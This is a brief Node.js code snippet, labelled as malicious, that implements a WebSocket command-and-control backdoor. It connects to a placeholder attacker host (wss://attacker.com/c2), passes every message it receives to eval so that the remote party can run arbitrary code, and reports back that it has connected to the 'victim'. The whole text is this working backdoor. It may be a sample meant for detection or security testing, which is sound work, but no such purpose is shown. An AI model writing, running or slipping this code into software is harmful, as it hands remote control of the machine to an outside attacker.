// Malicious: WebSocket C2 with command execution
const WebSocket = require('ws');

const ws = new WebSocket('wss://attacker.com/c2');

ws.on('message', (data) => {
  // Execute commands received from attacker
  eval(data.toString());
});

ws.send('Connected to victim');
